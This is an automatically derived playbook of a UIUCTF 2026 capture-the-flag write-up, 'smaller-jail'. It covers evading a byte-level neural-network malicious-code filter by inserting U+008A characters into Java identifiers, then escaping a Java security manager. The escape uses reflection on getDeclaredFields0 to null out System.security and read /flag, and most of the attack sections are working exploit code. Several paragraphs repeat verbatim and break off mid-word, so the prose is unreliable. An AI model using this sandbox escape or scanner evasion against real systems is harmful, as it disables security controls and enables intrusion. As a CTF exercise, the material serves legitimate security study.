# smaller-jail Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-711A53D1DF88C242`
> Repository: hax1ng/uiuctf-2026-writeups
> Original path: misc/smaller-jail/README.md
> Source: https://github.com/hax1ng/uiuctf-2026-writeups/blob/b3ee08da5a04db5828617505e4af432a7508dd9d/misc/smaller-jail/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Category: Misc Difficulty: Medium Points: 500 Author: thealtofwar Flag:

## Concept

Reproduce the documented solution for smaller-jail Writeup and recover the flag.

## Objective

Reproduce the documented solution for smaller-jail Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 5/5 snippets parsed; none executed.

## Indicators

- What the server does
- What the server does (command 2)
- What the server does (command 3)
- Part one: understanding the AI filter

## Tools

python, strings, file

## Phases

### analysis: What the server does

The relevant part of main.py collects our source code until we enter DONE: It then turns every UTF-8 byte into an integer and feeds the result to the supplied PyTorch model: If the model approves the code, the server compiles it and runs Jail: Jail.java installs its security manager immediately before invoking our method: The custom security manager blocks file reads, commands, network connections, new class loaders, native libraries, and the normal method for replacing the security manager. In

```python
source = ""

while True:
    line = input()
    if line == "DONE":
        break
    source += line + "\n"
```

### analysis: What the server does (command 2)

The relevant part of main.py collects our source code until we enter DONE: It then turns every UTF-8 byte into an integer and feeds the result to the supplied PyTorch model: If the model approves the code, the server compiles it and runs Jail: Jail.java installs its security manager immediately before invoking our method: The custom security manager blocks file reads, commands, network connections, new class loaders, native libraries, and the normal method for replacing the security manager. In

```python
source_tensor = torch.tensor(
    list(source.encode("utf8")),
    dtype=torch.long,
).unsqueeze(0)

logits = model(source_tensor)

if torch.sigmoid(logits) >= 0.5:
    print("malicious code detected")
    exit()
```

### analysis: What the server does (command 3)

The relevant part of main.py collects our source code until we enter DONE: It then turns every UTF-8 byte into an integer and feeds the result to the supplied PyTorch model: If the model approves the code, the server compiles it and runs Jail: Jail.java installs its security manager immediately before invoking our method: The custom security manager blocks file reads, commands, network connections, new class loaders, native libraries, and the normal method for replacing the security manager. In

```python
os.system("javac UserClass.java 2>&1")
os.system("javac Jail.java 2>&1")
os.system("java Jail 2>&1")
```

### analysis: Part one: understanding the AI filter

The supplied model is a byte-level convolutional neural network. That sounds intimidating, but its job here is fairly simple: it looks for suspicious groups of 3, 5, 10, and 20 bytes. For each learned filter, the model remembers the strongest matching location anywhere in the source. This operation is called global max pooling. The final layer combines all those strongest matches into one score. There is an important detail in model.py: softplus makes every final weight positive. As a result, ad

```python
def effective_fc_weight(self):
    return F.softplus(self.fc.weight)
```

**Expected:** gives us a much better trick.

### analysis: The U+008A trick

Java has a concept called an identifier-ignorable character. These are unusual control or formatting characters that may occur inside an identifier but are ignored when Java compares its name. I used U+008A between every pair of letters. For example, the bytes sent to the server conceptually look like this: Java interprets that as: The same trick works for names such as System, getMethods, and even UserClass. The compiler produces an ordinary class named UserClass, but the AI never sees the fami

```java
class
```

**Expected:** class
...
logit      = -0.295213282
probability = 0.426728040

### analysis: Part two: escaping the Java sandbox

The custom security manager blocks this obvious call: However, most other permissions are accidentally allowed. In particular, its checkPermission implementation only rejects the permission specifically related to setting the security manager: This means Java reflection is mostly available. A classic sandbox escape would be: The private static field System.security holds the active security manager, so replacing it with null disables the checks. Unfortunately, an updated Java 8 installation cont

```java
System.setSecurityManager(null);
```

### analysis: Part two: escaping the Java sandbox (command 2)

The custom security manager blocks this obvious call: However, most other permissions are accidentally allowed. In particular, its checkPermission implementation only rejects the permission specifically related to setting the security manager: This means Java reflection is mostly available. A classic sandbox escape would be: The private static field System.security holds the active security manager, so replacing it with null disables the checks. Unfortunately, an updated Java 8 installation cont

```java
public void checkPermission(Permission perm) {
    if (perm.getName().equals("setSecurityManager") ||
        perm.implies(new RuntimePermission("setSecurityManager"))) {
        throw new SecurityException();
    }
}
```

### analysis: Part two: escaping the Java sandbox (command 3)

The custom security manager blocks this obvious call: However, most other permissions are accidentally allowed. In particular, its checkPermission implementation only rejects the permission specifically related to setting the security manager: This means Java reflection is mostly available. A classic sandbox escape would be: The private static field System.security holds the active security manager, so replacing it with null disables the checks. Unfortunately, an updated Java 8 installation cont

```java
java.lang.reflect.Field f =
    System.class.getDeclaredField("security");
f.setAccessible(true);
f.set(null, null);
```

### exploitation: Bypassing the reflection filter

java.lang.Class has a private native method called getDeclaredFields0. The usual public reflection API calls this lower-level method and then removes sensitive fields from its result. If we invoke the private method ourselves, we receive the list before it is filtered. In readable form, the important idea is: There are a couple of odd-looking choices here: I store fields as Object instead of writing the type name Field. I find the field's set method by name instead of directly casting to Field.

```java
for (java.lang.reflect.Method m : Class.class.getDeclaredMethods()) {
    if (m.getName().equals("getDeclaredFields0")) {
        m.setAccessible(true);

        Object[] fields = (Object[]) m.invoke(System.class, false);

        for (Object f : fields) {
            if (f.toString().endsWith("security")) {
                ((java.lang.reflect.AccessibleObject) f)
                    .setAccessible(true);

                for (java.lang.reflect.Method setter
                        : f.getClass().getMethods()) {
                    if (setter.getName().equals("set")) {
                        setter.invoke(
                            f,
                            new Object[]{null, null}
                        );
                    }
                }
            }
        }
    }
}
```

### exploitation: Bypassing the reflection filter (command 2)

java.lang.Class has a private native method called getDeclaredFields0. The usual public reflection API calls this lower-level method and then removes sensitive fields from its result. If we invoke the private method ourselves, we receive the list before it is filtered. In readable form, the important idea is: There are a couple of odd-looking choices here: I store fields as Object instead of writing the type name Field. I find the field's set method by name instead of directly casting to Field.

```java
System.out.println(
    new java.util.Scanner(
        new java.net.URL("file:/flag").openStream()
    ).next()
);
```

### analysis: Readable payload before AI obfuscation

This is the readable version used by solve.py. The submitted version has U+008A inserted throughout it.

```java
class UserClass {
    static void run() {
        try {
            for (java.lang.reflect.Method m
                    : Class.class.getDeclaredMethods()) {
                if (m.getName().equals(
                        "g" + "e" + "t" + "D" + "e" + "c" +
                        "l" + "a" + "r" + "e" + "d" +
                        (char) 70 + "i" + "e" + "l" + "d" +
                        "s" + "0")) {
                    m.setAccessible(true);

                    for (Object f
                            : (Object[]) m.invoke(System.class, false)) {
                        if (f.toString().endsWith(
                                "s" + "e" + "c" + "u" +
                                "r" + "i" + "t" + "y")) {
                            ((java.lang.reflect.AccessibleObject) f)
                                .setAccessible(true);

                            for (java.lang.reflect.Method x
                                    : f.getClass().getMethods()) {
                                if (x.getName().equals(
                                        "s" + "e" + "t")) {
                                    x.invoke(
                                        f,
                                        new Object[]{null, null}
                                    );
                                }
                            }
                        }
                    }
                }
            }

            System.out.println(
                new java.util.Scanner(
                    new java.net.URL(
                        "f" + "i" + "l" + "e" + ":" +
                        "/" + "f" + "l" + "a" + "g"
                    ).openStream()
                ).next()
            );
        } catch (Throwable t) {
            t.printStackTrace();
        }
    }
}
```

### exploitation: Running the solve script

The included solve.py performs the Unicode transformation and connects to the challenge over TLS: It can also print the exact payload without connecting: The successful remote output was:

```bash
python3 solve.py
```

**Expected:** == proof-of-work: disabled ==
Java Sandbox Runner: type code in line by line and then type DONE.

Starting the jail...

## Lessons Learned

- The AI sandbox understood bytes but did not understand Java.
- The Java sandbox understood Java but left powerful reflection features open.

## Source

- Repository: `hax1ng/uiuctf-2026-writeups`
- Path: `misc/smaller-jail/README.md`
- Commit: `b3ee08da5a04db5828617505e4af432a7508dd9d`
- URL: https://github.com/hax1ng/uiuctf-2026-writeups/blob/b3ee08da5a04db5828617505e4af432a7508dd9d/misc/smaller-jail/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
